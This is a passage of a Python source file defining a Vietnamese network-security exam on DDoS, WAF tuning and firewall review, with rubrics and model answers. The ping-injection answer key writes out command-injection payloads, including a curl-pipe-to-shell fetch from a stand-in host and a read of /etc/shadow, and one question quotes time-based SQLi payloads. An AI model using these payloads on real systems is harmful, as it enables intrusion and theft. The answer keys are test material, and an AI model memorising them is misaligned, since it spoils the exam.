             'Nguồn là botnet thật; chặn 10 IP gửi nhiều SYN nhất',
             'Nguồn giả mạo ngẫu nhiên; tăng tcp_synack_retries',
             'Nguồn là một IP đổi cổng liên tục; chặn IP quét đó'],
            0, '*Statistics → Endpoints* cho thấy hơn một nghìn IP nguồn khác nhau, mỗi IP chỉ gửi đúng 1 gói SYN và không có ACK phản hồi — dấu hiệu **SYN flood giả mạo IP nguồn ngẫu nhiên**. Bật **SYN cookies** giúp server không cần lưu state trong backlog `SYN_RECV` cho tới khi nhận ACK thật.',
            why=['',
                 'Mỗi IP chỉ xuất hiện 1 lần và không có IP nào hoàn tất bắt tay nên đây là **IP giả mạo (spoofed IP)**; việc chặn 10 IP không có tác dụng vì IP luôn thay đổi ngẫu nhiên.',
                 'Tăng `tcp_synack_retries` khiến server giữ các kết nối nửa mở trong backlog lâu hơn và gửi lại `[SYN, ACK]` nhiều lần hơn, làm cạn kiệt tài nguyên nhanh hơn (cần **giảm** chứ không tăng).',
                 'Capture ghi nhận hàng nghìn **địa chỉ IP nguồn khác nhau**, không phải một IP đơn lẻ đổi cổng nguồn.']),
        inp('q27', 1, 'PCAP', 'Tốc độ SYN trung bình của đợt flood khoảng bao nhiêu **gói/giây** (pps)?', regex(r'^\D*(5[5-9]\d|6[0-4]\d|650)\D*$'), '≈ <<P_FLOOD_PPS>> pps',
            '<<P_FLOOD_N>> SYN / ~2 giây. *Statistics → IO Graph* (interval 100 ms) hoặc `tshark -q -z io,stat,1,"tcp.flags==0x002"`. Trong thực tế, đội Anti-DDoS theo dõi **PPS** chứ không chỉ bps: flood gói nhỏ làm sập thiết bị theo PPS trước khi đầy băng thông.', 'số'),

        section('s22', 'B. Log Nginx (HTTP flood) & WAF – OWASP CRS (15 điểm)',
                'Cổng tin tức `portal.lab` (Nginx + ModSecurity v3/CRS 4.8 làm reverse proxy/WAF, +0700) ngày **10/12/2026**. '
                'Access log định dạng `... "$request" $status $body_bytes_sent "$http_referer" "$http_user_agent" rt=$request_time`. '
                'Lúc **14:13:00**, đội trực đã bật `limit_req` trả **429**. Đọc kỹ phần ghi chú vận hành ở đầu WAF log.',
                ['access', 'auth']),
        inp('q28', 1, 'Log', 'Endpoint bị **HTTP GET flood** là gì? (chỉ path)', contains('/search'), '/search',
            '`awk \'{print $7}\' access.log | cut -d? -f1 | sort | uniq -c | sort -rn | head` → `/search` chiếm áp đảo từ <<L_FLOOD_START>>–<<L_FLOOD_END>>.', '/path'),
        inp('q29', 1, 'Log', 'Có bao nhiêu **IP bot** tham gia flood (cùng UA, không referer, chỉ gọi /search)?', exact('<<L_BOT_N>>'), '<<L_BOT_N>>',
            '`grep \'"GET /search?q=\' access.log | grep \'"-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120\' | awk \'{print $1}\' | sort -u | wc -l` — đến từ 3 dải /24: 103.97.125.0, 45.142.212.0, 194.180.48.0.', 'số'),
        inp('q30', 1, 'Log', 'Giây nào có **số request cao nhất** (HH:MM:SS)?', contains('<<L_PEAK_TS>>'), '<<L_PEAK_TS>> (<<L_PEAK_N>> request)',
            '`awk \'{print substr($4,14,8)}\' access.log | sort | uniq -c | sort -rn | head -1`.', 'HH:MM:SS'),
        mcq('q31', 2, 'Log', 'Vì sao attacker chọn `/search?q=<chuỗi ngẫu nhiên>` và dấu hiệu nào **phân biệt bot với người dùng thật**?',
            ['q ngẫu nhiên phá cache; bot không Referer, không tải asset',
             'q ngẫu nhiên dò SQLi; bot dùng UA lạ và tải đủ CSS/JS',
             '/search không bật HTTPS; bot có Referer Google',
             'q ngẫu nhiên vượt WAF; không phân biệt được bot'],
            0, 'Tham số `q` đổi liên tục tạo **cache miss**, đẩy mọi request xuống backend gây cạn kết nối/CPU. Giảm thiểu L7: cache kết quả search với **key chuẩn hóa**, rate-limit riêng `/search`, JS challenge/CAPTCHA cho client không chạy JS, chặn theo fingerprint (UA + JA4 + header order), bảo vệ DB bằng timeout/queue.',
            why=[
                'Chuỗi `q` ngẫu nhiên khiến cache key luôn mới (cache miss) ép backend xử lý; bot tự động chỉ GET đường dẫn gốc mà không tải CSS/JS/ảnh và không có `Referer` như trình duyệt thật.',
                'Chuỗi `q` là ký tự ngẫu nhiên, không chứa payload SQL; bot dùng **cùng một UA Chrome/120 phổ biến** và không tải asset CSS/JS.',
                'Endpoint `/search` vẫn chạy qua HTTPS bình thường; bot gửi request trực tiếp nên không có `Referer` từ trang tìm kiếm hay Google.',
                'WAF kiểm tra chữ ký/hành vi chứ không bị qua mặt chỉ bằng chuỗi `q` ngẫu nhiên; có thể phân biệt rõ bot qua hành vi không tải asset, thiếu `Referer` và tần suất request.',
            ]),
        mcq('q32', 2, 'Log', 'Diễn biến status code của bot: **200 (rt tăng dần tới ~6 s) → 502/504 → 429**. Giải thích đúng?',
            ['Backend quá tải gây 502/504; 429 từ limit_req',
             'WAF chặn bot gây 502/504; 429 do backend sập',
             'Mạng của bot nghẽn gây rt tăng; 502/504 do bot ngắt kết nối',
             'Backend bị SQLi gây 502/504; 429 do DB khóa bảng'],
            0, 'Khi backend quá tải, request xếp hàng làm `rt` tăng tới khi hết `proxy_read_timeout` hoặc cạn worker → Nginx trả `502`/`504`; sau đó `limit_req` kích hoạt trả `429` ngay tại Nginx (`rt≈0`). Đọc log flood phải kết hợp **status + rt + kích thước** (người dùng thật trong 14:12:20–14:13:00 cũng nhận 502/504 → tác động SLA).',
            why=[
                'Backend cạn kết nối/worker khiến upstream timeout sinh `502`/`504`; khi vượt ngưỡng tốc độ, Nginx `limit_req` chặn sớm bằng `429 Too Many Requests`.',
                'WAF chặn trả về `403 Forbidden`, không phải `502`/`504`; `429` do lớp rate-limit của Nginx trả về chứ không phải do backend sập.',
                '`rt` (request_time) đo phía server nên không phản ánh nghẽn mạng phía bot; client/bot tự ngắt kết nối giữa chừng sinh mã `499`, không phải `502`/`504`.',
                'Chuỗi tìm kiếm ngẫu nhiên gây quá tải xử lý chứ không phải SQLi; `429` được trả ngay tại Nginx (`rt≈0`) mà không đi tới backend hay DB.',
            ]),
        inp('q33', 1, 'Log', 'Rule CRS nào gây **false positive** chặn bình luận của người dùng thật `113.161.44.87`? (ghi ID)', exact('942100'), '942100 (SQL Injection Attack Detected via libinjection) trên ARGS:content',
            'Bình luận chứa cụm "select from … 1 or 2 … --" → libinjection nhận nhầm thành SQLi, cộng điểm anomaly ≥ 5 → 949110 chặn 403.', 'rule id'),
        mcq('q34', 2, 'Log', 'Cách **tuning** false positive này đúng nhất?',
            ['Loại ARGS:content khỏi 942100 ở /blog/comment',
             'Tắt rule 942100 trên toàn bộ site',
             'Đặt SecRuleEngine DetectionOnly cho toàn /blog',
             'Tăng ngưỡng anomaly lên 20 cho toàn site'],
            0, 'Nguyên tắc tuning WAF: exclusion phải **hẹp nhất có thể** (đúng rule × đúng biến × đúng URL), có ghi chú/ticket, review định kỳ và kiểm thử lại bằng payload thật. Cú pháp mẫu: `SecRule REQUEST_FILENAME "@streq /blog/comment" "id:1001,phase:1,pass,nolog,ctl:ruleRemoveTargetById=942100;ARGS:content"`.',
            why=[
                'Chỉ loại trừ đúng biến `ARGS:content` khỏi đúng rule `942100` tại `/blog/comment`, vừa hết false positive vừa giữ nguyên bảo vệ SQLi ở mọi tham số và URL khác.',
                'Tắt rule `942100` toàn site làm mất lớp phát hiện SQLi cho mọi endpoint khác trên ứng dụng.',
                'Đặt `DetectionOnly` cho toàn `/blog` khiến WAF chỉ ghi log mà không chặn bất kỳ cuộc tấn công nào vào khu vực blog.',
                'Tăng ngưỡng anomaly lên 20 toàn site làm nhiều payload tấn công thật có điểm dưới 20 bị bỏ lọt.',
            ]),
        inp('q35', 2, 'Log', 'Một request **SQLi time-based lọt qua WAF** (false negative) – nằm trong access log nhưng **không có** trong WAF log. Hàm SQL nào được dùng trong payload?', contains('sleep'), 'SLEEP (tại /api/product?id=, rt ≈ 5 s, IP 45.95.147.10)',
            '`awk \'$NF ~ /rt=[5-9]/\' access.log` → `/api/product?id=12 AND SLEEP(5)` trả 200 với rt 5.04 s, và payload `IF(SUBSTRING(version(),1,1)=\'8\',SLEEP(5),0)` → **khai thác thành công** (đoán được phiên bản DB). Nguyên nhân: exclusion `ctl:ruleEngine=Off` cho toàn bộ `/api/product` (ghi chú vận hành) – tắt WAF cả endpoint thay vì sửa FP hẹp.', 'tên hàm'),
        short('q36', 3, 'Log', 'Viết **báo cáo ngắn** cho ca trực: (1) đánh giá đợt HTTP flood và hiệu quả biện pháp, (2) tình trạng WAF (FP, FN, tấn công bị chặn), (3) khuyến nghị.',
              [('Flood: thời gian, endpoint, số bot, đỉnh RPS, tác động 502/504 cho cả user thật, 429 sau khi bật limit_req', 1),
               ('WAF: các tấn công bị chặn (942100 SQLi, 932100 cmd injection, 930100 traversal, 913100 nikto), FP 942100 ở /blog/comment, FN SLEEP ở /api/product do exclusion rộng', 1),
               ('Khuyến nghị: cache + rate-limit /search, challenge, chặn 3 dải /24 tạm thời; sửa exclusion hẹp, bật lại WAF cho /api/product, vá SQLi bằng prepared statement, điều tra rò rỉ DB; giám sát rt/5xx', 1)],
              """### Đáp án mẫu
**1. HTTP flood:** <<L_FLOOD_START>>–<<L_FLOOD_END>>, <<L_BOT_N>> IP từ 3 dải /24 (103.97.125.0/24, 45.142.212.0/24, 194.180.48.0/24), GET `/search?q=<random>` (cache-busting), cùng UA Chrome/120, không Referer/asset. Đỉnh <<L_PEAK_N>> req/s lúc <<L_PEAK_TS>>. Backend quá tải: rt → 6 s, sau đó **502/504** ~40 s (**người dùng thật cũng lỗi**). Từ 14:13:00 `limit_req` trả **429** tại edge → dịch vụ phục hồi.
**2. WAF:** chặn đúng SQLi `/search` (942100), command injection `/tools/ping` (932100 + 930120), path traversal `/download` (930100), scanner Nikto (913100). **FP:** 942100 chặn bình luận hợp lệ của 113.161.44.87. **FN nghiêm trọng:** 45.95.147.10 khai thác **time-based SQLi** `/api/product?id` (SLEEP(5), rt 5.04 s) vì exclusion `ctl:ruleEngine=Off` tắt WAF toàn endpoint.
**3. Khuyến nghị:**
- Tạm chặn 3 dải /24 + 45.95.147.10; giữ limit_req; thêm **cache** cho `/search` với key chuẩn hóa, rate-limit riêng, JS challenge; cân nhắc Anti-DDoS/CDN.
- Thay exclusion `ruleEngine=Off` bằng exclusion hẹp (rule × biến); exclusion 942100 cho `ARGS:content` ở `/blog/comment`.
- Dev vá SQLi `/api/product` (prepared statement), rà log DB xem dữ liệu đã bị trích xuất chưa, đổi mật khẩu DB.
- Alert: rt p95, tỷ lệ 5xx, số IP mới/phút trên `/search`, request rt ≥ 5 s có từ khóa SQL."""),
    ]

    p3 = [
        section('s31', 'A. Review cấu hình & code thiết bị biên (15 điểm)',
                'Với mỗi đoạn: **(1)** bấm chọn các dòng gây lỗi (chấm tự động, 1 điểm), **(2)** mô tả cách khai thác/payload, **(3)** viết lại bản vá.'),
        codebug('q37', 5, 'Firewall', 'Đoạn A – Script iptables cho reverse proxy (eth0: Internet, eth1: 10.30.0.0/24, IP public 203.0.113.10)', 'bash', '''
#!/bin/sh
iptables -F
iptables -t nat -F
iptables -P INPUT ACCEPT
iptables -P FORWARD ACCEPT
iptables -A INPUT -i lo -j ACCEPT
iptables -A INPUT -p tcp -m multiport --dports 80,443 -j ACCEPT
iptables -A INPUT -p tcp --dport 22 -j ACCEPT
iptables -A INPUT -p icmp -j ACCEPT
iptables -A INPUT -s 10.30.0.0/24 -j ACCEPT
iptables -A INPUT -j DROP
iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 8443 -j DNAT --to-destination 10.30.0.80:443
iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
''', [5, 8], [4, 5, 8, 9, 10, 11, 12], 'Chỉ ra các dòng gây lỗi chính (có 2 lỗi nghiêm trọng), hậu quả và bản vá.',
                [('Hậu quả: FORWARD mặc định ACCEPT → host thành router mở, Internet có thể đi vào mạng 10.30.0.0/24 (và DNAT 8443 không được kiểm soát); SSH mở cho cả Internet → brute-force; thiếu rule ESTABLISHED,RELATED nên phản hồi cho kết nối do host khởi tạo (DNS, apt) bị DROP; `-s 10.30.0.0/24` không gắn `-i eth1` → spoof nguồn từ eth0', 2),
                 ('Bản vá: policy DROP cho INPUT/FORWARD, conntrack ESTABLISHED,RELATED trước, INVALID drop, SSH chỉ từ mạng quản trị + rate-limit (hashlimit/recent), FORWARD chỉ cho DNAT cụ thể, ICMP giới hạn, chống spoof (rp_filter, gắn interface), `net.ipv4.tcp_syncookies=1`', 2)],
                """**Root cause:**
- Dòng 5: `FORWARD ACCEPT` – máy có MASQUERADE/DNAT nên đóng vai router; mọi gói đi xuyên qua đều được chấp nhận → Internet có thể định tuyến vào LAN nội bộ.
- Dòng 8: SSH mở cho **toàn Internet** (brute-force, khai thác CVE OpenSSH).
- Thiếu `ESTABLISHED,RELATED` → phản hồi DNS/HTTP của chính host bị dòng 11 DROP; dòng 10 tin `-s 10.30.0.0/24` mà không ràng buộc `-i eth1` → nguồn giả mạo từ eth0 lọt qua (nếu rp_filter tắt). Dòng 4 để INPUT ACCEPT trong lúc script chạy (cửa sổ hở).

**Bản vá (iptables):**
```bash
#!/bin/sh
set -e
sysctl -w net.ipv4.tcp_syncookies=1 net.ipv4.conf.all.rp_filter=1
iptables -P INPUT DROP; iptables -P FORWARD DROP; iptables -P OUTPUT ACCEPT
iptables -F; iptables -t nat -F
iptables -A INPUT -m conntrack --ctstate INVALID -j DROP
iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
iptables -A INPUT -i lo -j ACCEPT
iptables -A INPUT -i eth0 -p tcp -m multiport --dports 80,443 -m conntrack --ctstate NEW -j ACCEPT
iptables -A INPUT -i eth1 -s 10.30.0.0/24 -p tcp --dport 22 -m conntrack --ctstate NEW \\
         -m hashlimit --hashlimit-name ssh --hashlimit-mode srcip --hashlimit-upto 5/min -j ACCEPT
iptables -A INPUT -p icmp --icmp-type echo-request -m limit --limit 10/s -j ACCEPT
iptables -A FORWARD -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
iptables -A FORWARD -i eth0 -o eth1 -d 10.30.0.80 -p tcp --dport 443 -m conntrack --ctstate NEW,DNAT -j ACCEPT
iptables -A FORWARD -i eth1 -o eth0 -s 10.30.0.0/24 -j ACCEPT
iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 8443 -j DNAT --to-destination 10.30.0.80:443
iptables -t nat -A POSTROUTING -o eth0 -s 10.30.0.0/24 -j MASQUERADE
```
Lưu ý thứ tự xử lý: **nat PREROUTING (DNAT) chạy trước filter FORWARD** → rule FORWARD phải so với IP/port **sau DNAT** (10.30.0.80:443)."""),
        codebug('q38', 5, 'AppSec', 'Đoạn B – Trang "Diagnostics → Ping" trên web quản trị thiết bị mạng (Python/Flask)', 'python', '''
import subprocess
from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.route("/tools/ping")
@admin_required
def ping():
    host = request.args.get("host", "")
    count = request.args.get("count", "4")
    if len(host) > 64:
        return "host too long", 400
    cmd = f"ping -c {count} -W 1 {host}"
    out = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=15)
    return render_template_string("<pre>" + out.stdout + "</pre>")
''', [13, 14], [10, 13, 14, 15], 'Chỉ ra dòng gây lỗi, payload và bản vá.',
                [('Payload command injection qua `host` hoặc `count`: `8.8.8.8;id`, `$(curl http://x/s|sh)`, `count=1;cat /etc/shadow`, `host=8.8.8.8%0aid`; nêu thêm SSTI/XSS do render_template_string ghép output; liên hệ rule CRS 932100 và cách attacker né (`${IFS}`, `$(…)`)', 2),
                 ('Bản vá: validate host bằng ipaddress/regex hostname, count là int trong khoảng 1–10, gọi `subprocess.run([...], shell=False)` với `--` trước tham số, escape output (template có autoescape), CSRF + audit log, chạy với user ít quyền', 2)],
                """**Root cause:** dòng 13 ghép chuỗi input vào lệnh, dòng 14 chạy với `shell=True` → **OS Command Injection** (thiết bị mạng thường chạy web quản trị bằng root → chiếm thiết bị). Dòng 15 ghép output vào `render_template_string` → **SSTI/XSS** phụ.

**Payload:**
```
/tools/ping?host=8.8.8.8;id
/tools/ping?host=8.8.8.8$(curl${IFS}http://203.0.113.66/s|sh)
/tools/ping?count=1;cat${IFS}/etc/shadow;&host=8.8.8.8
```
(`@admin_required` không cứu được: kết hợp CSRF hoặc tài khoản admin yếu/mặc định.)

**Bản vá:**
```python
import ipaddress, re, subprocess
from flask import abort, render_template
HOST_RE = re.compile(r"^(?=.{1,253}$)([a-zA-Z0-9-]{1,63}\\.)*[a-zA-Z0-9-]{1,63}$")

@app.route("/tools/ping", methods=["POST"])          # + CSRF token
@admin_required
def ping():
    host = request.form.get("host", "")
    try:
        ipaddress.ip_address(host)
    except ValueError:
        if not HOST_RE.match(host):
            abort(400)
    count = request.form.get("count", type=int, default=4)
    if not 1 <= count <= 10:
        abort(400)
    out = subprocess.run(["ping", "-c", str(count), "-W", "1", "--", host],
                         shell=False, capture_output=True, text=True, timeout=15)
    audit_log("diag.ping", user=current_user.id, host=host)
    return render_template("ping.html", output=out.stdout)   # Jinja2 autoescape
```"""),
        codebug('q39', 5, 'Anti-DDoS', 'Đoạn C – Cấu hình Nginx ở edge (không có CDN phía trước)', 'nginx', '''
http {
    limit_req_zone $http_x_forwarded_for zone=perip:10m rate=100r/s;
    client_header_timeout 300s;
    client_body_timeout 300s;
    keepalive_timeout 600s;

    upstream app { server 10.30.0.80:8080; }

    server {
        listen 443 ssl http2;
        location /search {
            proxy_pass http://app;
        }
        location / {
            limit_req zone=perip burst=20 nodelay;
            proxy_pass http://app;
        }
    }
}
''', [2, 3, 4, 11], [2, 3, 4, 5, 11, 12, 15], 'Chỉ ra các dòng tạo điều kiện cho L7 DDoS (4 dòng), cách tấn công và bản vá.',
                [('Tấn công: (1) key rate-limit là header X-Forwarded-For do client tự đặt → mỗi request một giá trị ngẫu nhiên là bypass; header thiếu → key rỗng không bị giới hạn; (2) timeout 300 s → **Slowloris/Slow POST** giữ kết nối/fd; (3) `/search` không rate-limit, không cache → GET flood cache-busting', 2),
                 ('Bản vá: `$binary_remote_addr` (hoặc real_ip từ CDN tin cậy), timeout 10 s, `limit_conn`, limit_req riêng cho /search (rate thấp) + `proxy_cache` với key chuẩn hóa, `limit_req_status 429`, `proxy_read_timeout` ngắn, `max_conns` upstream, keepalive_timeout ngắn', 2)],
                """**Root cause:**
- Dòng 2: key `$http_x_forwarded_for` – **client kiểm soát** → gửi `X-Forwarded-For: <random>` là mỗi request một "IP"; không gửi header thì key rỗng ⇒ **không bị giới hạn** (Nginx bỏ qua key rỗng).
- Dòng 3–4 (và 5): timeout rất dài → **Slowloris / R-U-Dead-Yet** chỉ cần vài nghìn kết nối gửi header/body nhỏ giọt là cạn `worker_connections`/fd.
- Dòng 11: `/search` (endpoint nặng nhất) **không có limit_req và không cache** → HTTP flood `/search?q=random`.

**Bản vá:**
```nginx
http {
    limit_req_zone  $binary_remote_addr zone=perip:20m  rate=20r/s;
    limit_req_zone  $binary_remote_addr zone=search:20m rate=2r/s;
    limit_conn_zone $binary_remote_addr zone=conn:10m;
    limit_req_status 429;  limit_conn_status 429;
    client_header_timeout 10s;  client_body_timeout 10s;
    send_timeout 10s;           keepalive_timeout 15s;
    client_max_body_size 1m;
    proxy_cache_path /var/cache/nginx/search levels=1:2 keys_zone=search:50m max_size=2g inactive=10m;

    upstream app { server 10.30.0.80:8080 max_conns=500; keepalive 64; }

    server {
        listen 443 ssl;  http2 on;
        limit_conn conn 50;
        location /search {
            limit_req zone=search burst=10 nodelay;
            proxy_cache search;
            proxy_cache_key "$scheme$host/search?q=$arg_q";      # bỏ tham số rác
            proxy_cache_valid 200 60s;  proxy_cache_lock on;      # gộp request trùng
            proxy_read_timeout 10s;
            proxy_pass http://app;
        }
        location / {
            limit_req zone=perip burst=40 nodelay;
            proxy_pass http://app;
        }
    }
}
```
Nếu có CDN/Anti-DDoS phía trước: dùng `set_real_ip_from <dải CDN>; real_ip_header X-Forwarded-For;` – chỉ tin header từ proxy tin cậy."""),

        section('s32', 'B. Thiết kế Anti-DDoS & phòng thủ theo chiều sâu (10 điểm)'),
        short('q40', 10, 'Defense', 'Một cổng thanh toán (uplink 2×10 Gbps, ASN riêng) đang bị **tấn công hỗn hợp**: (a) UDP/NTP/Memcached amplification ~**180 Gbps**; (b) **SYN flood** 8 Mpps giả mạo nguồn; (c) **HTTP flood** vào `/api/login` và `/search` từ ~20 000 IP proxy dân cư. Đồng thời API đăng nhập bị **credential stuffing** và `/api/orders/{id}` bị **vét ID (IDOR)**. Đề xuất kiến trúc phòng thủ theo 3 lớp **Network/Anti-DDoS-WAF**, **Application Logic**, **Monitoring/Alerting**; nêu rõ biện pháp nào xử lý loại tấn công nào và vì sao thiết bị on-prem không đủ.',
              [('Volumetric (a): vượt uplink → phải xử lý ở upstream: ISP/scrubbing center qua BGP diversion + GRE, Flowspec drop udp sport 123/11211/fragment, RTBH là phương án cuối (đánh đổi); giải thích vì sao on-prem vô dụng', 3),
               ('Protocol (b) & L7 (c): SYN cookies/SYN proxy, giới hạn conntrack/stateless filter; L7: WAF/CDN, rate-limit theo nhiều chiều (IP, session, fingerprint JA4, ASN), JS/challenge-response, cache, geo-blocking có cân nhắc, ưu tiên user đã đăng nhập', 2.5),
               ('Application: MFA/step-up, mật khẩu lộ, lockout mềm, lỗi chung; object-level authorization cho /api/orders/{id}, ID không đoán được, 404 đồng nhất; circuit breaker/queue bảo vệ DB', 2),
               ('Monitoring: NetFlow/sFlow + ngưỡng bps/pps/CPS theo baseline, tự động kích hoạt diversion; Prometheus/Grafana (5xx, p95, conntrack), SIEM correlation cho login fail & IDOR; runbook/playbook, liên lạc ISP, diễn tập', 2.5)],
              """### Đáp án mẫu
**Vì sao on-prem không đủ:** 180 Gbps ≫ uplink 20 Gbps – đường truyền đã nghẽn **trước khi** gói tới thiết bị của mình; firewall stateful còn chết vì 8 Mpps SYN (conntrack). ⇒ cần lọc **ở upstream**.

**1. Network / Anti-DDoS / WAF**
- *(a) Volumetric:* hợp đồng **Anti-DDoS của ISP/scrubbing center**: phát hiện qua NetFlow → **BGP diversion** (quảng bá /24 qua scrubbing) → lọc → trả traffic sạch qua **GRE/MPLS**. Song song đẩy **Flowspec**: drop `udp src-port 123, 11211, 19, 1900`, fragment UDP tới dải bị tấn công. **RTBH** /32 chỉ dùng khi IP bị nhắm không quan trọng (chấp nhận mất IP đó để cứu cả mạng).
- *(b) SYN flood:* scrubbing/SYN proxy (xác thực bắt tay trước khi chuyển), `tcp_syncookies`, bảng raw NOTRACK, lọc stateless bằng XDP/ACL phần cứng, BCP38 phía nguồn.
- *(c) HTTP flood:* CDN/WAF reverse proxy: rate-limit đa chiều (IP, cookie phiên, fingerprint **JA4**/header order, ASN), **challenge-response** (JS/PoW/CAPTCHA) cho client lạ, cache `/search` với key chuẩn hóa, ưu tiên/whitelist phiên đã đăng nhập & app có attestation, geo-blocking tạm thời nếu khách hàng chỉ ở VN; OWASP CRS ở chế độ anomaly scoring, tuning FP/FN.

**2. Application logic**
- Login: MFA/step-up theo rủi ro, chặn mật khẩu đã lộ, progressive delay + khóa mềm theo **tài khoản**, thông báo lỗi chung, device binding.
- IDOR: kiểm tra `order.customer_id == session.customer_id` (object-level authZ) ở server cho mọi request; ID ngẫu nhiên (UUID) làm lớp phụ; trả 404 đồng nhất; giới hạn số order khác nhau/phiên.
- Bảo vệ backend: timeout, **circuit breaker**, hàng đợi, pool kết nối DB giới hạn, degrade mode (tắt tính năng nặng như search khi quá tải).

**3. Monitoring / Alerting**
- NetFlow/sFlow: ngưỡng **bps, pps, CPS**, top protocol/port/src ASN → tự động kích hoạt diversion.
- Prometheus + Grafana / Zabbix: RPS, tỷ lệ 5xx/429, p95 latency, conntrack %, CPU softirq, fd; Alertmanager theo baseline.
- SIEM: tỷ lệ login fail toàn cục & theo username, login thành công sau chuỗi fail, một phiên truy cập > N order ID.
- Quy trình: runbook DDoS (ai gọi ISP, ngưỡng kích hoạt, kênh liên lạc dự phòng), diễn tập định kỳ, báo cáo sau sự cố.""", template=False),
    ]

    p4 = [
        section('s41', 'Scripting & Tự động hóa (20 điểm)', 'Dữ liệu: Nginx access log ngày 10/12/2026, 15:00–15:30 (+0700), có một đợt flood vào `/search`.', ['part4']),
        script('q41', 20, 'Scripting', SCRIPT03,
               [('Parse đúng định dạng Nginx (regex + strptime, rt), bỏ query string, UTC', 3),
                ('Xử lý dòng hỏng (TLS handshake rác, dòng error.log lẫn vào, status "2OO"…): đếm malformed, không crash', 3),
                ('Streaming + sliding window bằng deque; bộ nhớ O(số IP × cửa sổ)', 3),
                ('Kết quả đúng: ngưỡng "> N" (IP đúng 100 request không bị chặn), bắt IP burst vắt qua ranh giới phút, không chặn nhầm văn phòng NAT (~55 req/phút)', 5),
                ('Endpoint quá tải + report.json + blocklist.txt đúng', 2),
                ('Gọi API chặn: token từ biến môi trường, dry-run mặc định, timeout, xử lý lỗi mạng không làm mất report', 2),
                ('Code sạch: argparse, hàm tách bạch, exit code', 2)],
               """### Lời giải tham khảo (Python 3, chỉ dùng thư viện chuẩn)
```python
""" + _read('solve03_flood.py') + """```
### Kết quả kỳ vọng trên dữ liệu đề
- IP bị gắn cờ: **<<S_FLAGGED>>**; dòng hỏng: **<<S_MALFORMED>>** / <<S_TOTAL>>.
- Bẫy: `171.244.50.5` gửi **đúng 100** request/60 s → **không** chặn; `113.190.232.10` (văn phòng sau NAT, 220 request trong 4 phút) → không chặn – đây là lý do không nên đặt ngưỡng theo tổng request; `194.180.48.77` burst 110 request **vắt qua ranh giới phút** → chỉ cửa sổ trượt mới bắt được.
### Bash nhanh khi đang trực (đếm theo phút cố định – kém chính xác hơn)
```bash
awk '{split($4,t,":"); print $1, t[2]":"t[3]}' part4_flood_access.log | sort | uniq -c | awk '$1>100{print $2}' | sort -u
```
### Lưu ý vận hành
Blocklist nên có **TTL** (IP proxy dân cư bị tái sử dụng), whitelist IP đối tác/monitoring, và log lại ai/khi nào chặn.""", 'part4'),
    ]

    return {
        'id': 'vcs03', 'title': 'Đề 03 – Network Security: Anti-DDoS · WAF · Firewall (sát JD VCS)',
        'short': 'Đề 03', 'durationMin': 120,
        'intro': 'Bối cảnh: bạn ứng tuyển **Network Security** – đội vận hành Firewall/IPS/WAF/Anti-DDoS cho hệ thống lưu lượng lớn. '
                 'Đề tập trung: mạng lõi & giao thức, DDoS L3/4/L7, tuning WAF (OWASP CRS), PCAP/log thực chiến, Linux networking/container, scripting & giám sát.\n\n' + COMMON_RULES,
        'parts': [
            {'id': 'p1', 'title': 'Phần 1 – Mạng lõi, Linux networking & TLS', 'points': 25, 'suggestMin': 25, 'goal': GOALS['p1'], 'items': p1},
            {'id': 'p2', 'title': 'Phần 2 – PCAP & Log: scan, ARP spoofing, SYN/HTTP flood, WAF', 'points': 30, 'suggestMin': 35, 'goal': GOALS['p2'], 'items': p2},
            {'id': 'p3', 'title': 'Phần 3 – Review cấu hình thiết bị biên & Thiết kế Anti-DDoS', 'points': 25, 'suggestMin': 35, 'goal': GOALS['p3'], 'items': p3},
            {'id': 'p4', 'title': 'Phần 4 – Scripting: phát hiện flood & tự động chặn', 'points': 20, 'suggestMin': 25, 'goal': GOALS['p4'], 'items': p4},
        ],
    }
